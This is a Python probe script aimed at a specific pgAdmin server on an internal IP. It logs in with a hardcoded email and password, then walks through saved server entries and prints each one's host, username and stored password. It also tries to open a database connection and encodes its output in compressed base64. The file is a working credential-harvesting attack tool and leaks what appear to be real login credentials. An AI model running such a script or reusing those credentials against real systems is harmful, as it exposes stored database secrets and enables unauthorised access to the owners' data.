#!/usr/bin/env python3
# i31371 probe2: enumerate server_group 2, verify group1, test pgAdmin connect to saved server
import http.client, json, re, urllib.parse, zlib, base64, sys

IP = '10.32.162.122'
EMAIL = 'movespring.pgadmin@rewardgateway.com'
PWD = 'sjbixlKB9OW79cl'
OUT = []

def P(*a):
    OUT.append(' '.join(str(x) for x in a))

def req(method, path, headers=None, body=None, timeout=25):
    conn = http.client.HTTPConnection(IP, 80, timeout=timeout)
    conn.request(method, path, body=body, headers=headers or {})
    r = conn.getresponse()
    data = r.read()
    hs = r.getheaders()
    conn.close()
    return r.status, hs, data

def get_cookie(hs, cur=None):
    for k, v in hs:
        if k.lower() == 'set-cookie' and v.startswith('pga4_session='):
            return v.split(';')[0]
    return cur

def js(s):
    return s.decode('utf8', 'replace') if isinstance(s, (bytes, bytearray)) else str(s)

try:
    st, hs, body = req('GET', '/login')
    ck = get_cookie(hs)
    m = re.search(rb'"csrfToken":\s*"([^"]+)"', body)
    csrf = m.group(1).decode()
    form = 'csrf_token=%s&email=%s&password=%s&language=en&internal_button=Login' % (
        urllib.parse.quote(csrf, safe=''), urllib.parse.quote(EMAIL, safe=''), urllib.parse.quote(PWD, safe=''))
    hdr = {'Content-Type': 'application/x-www-form-urlencoded', 'Content-Length': str(len(form))}
    if ck: hdr['Cookie'] = ck
    st, hs, body = req('POST', '/authenticate/login', hdr, form)
    ck2 = get_cookie(hs, ck)
    st, hs, u = req('GET', '/browser/js/utils.js', {'Cookie': ck2})
    mm = re.search(r"pgAdmin\['csrf_token'\]\s*=\s*'([^']+)'", js(u))
    tok = mm.group(1) if mm else ''
    P('LOGIN st=%d loc_ok ck=%s toklen=%d' % (st, bool(ck2), len(tok)))
    H = {'Cookie': ck2, 'X-pgA-CSRFToken': tok, 'Accept': 'application/json'}

    for gid in (1, 2):
        st, hs, b = req('GET', '/browser/server_group/obj/%d' % gid, H)
        P('SG %d st=%s %s' % (gid, st, js(b)[:200]))
        for sid in range(1, 9):
            st, hs, b = req('GET', '/browser/server/obj/%d/%d' % (gid, sid), H)
            t = js(b)
            if st == 200:
                try: d = json.loads(t)
                except Exception: P('  S %d/%d st=200 nonjson %s' % (gid, sid, t[:120])); continue
                P('  S %d/%d name=%r host=%r port=%s db=%r user=%r pw=%r shapw=%s shared=%s' % (
                    gid, sid, d.get('name'), d.get('host'), d.get('port'), d.get('db'), d.get('username'),
                    d.get('password'), d.get('save_password'), d.get('shared')))
            elif st == 410:
                P('  S %d/%d st=410' % (gid, sid))
            else:
                P('  S %d/%d st=%s %s' % (gid, sid, st, t[:120]))

    # test connect to saved server 1/1 (RO)
    for meth, ep in [('POST', '/browser/connect/server/1/1'), ('GET', '/browser/connect/server/1/1')]:
        try:
            st, hs, b = req(meth, ep, H, b'' if meth == 'POST' else None)
            P('CONNECT %s %s st=%s %s' % (meth, ep, st, js(b)[:400]))
        except Exception as e:
            P('CONNECT %s %s EXC %r' % (meth, ep, e))

    # after connect, list node tree for server 1
    for ep in ['/browser/nodes/1/1/', '/browser/nodes/1/', '/browser/server/1/1/databases']:
        st, hs, b = req('GET', ep, H)
        P('NODE %s st=%s %s' % (ep, st, js(b)[:500]))
except Exception as e:
    P('EXC', repr(e))

txt = '\n'.join(OUT)
print('LEN', len(txt))
print('ZB64 ' + base64.b64encode(zlib.compress(txt.encode('utf8', 'replace'), 9)).decode(), flush=True)
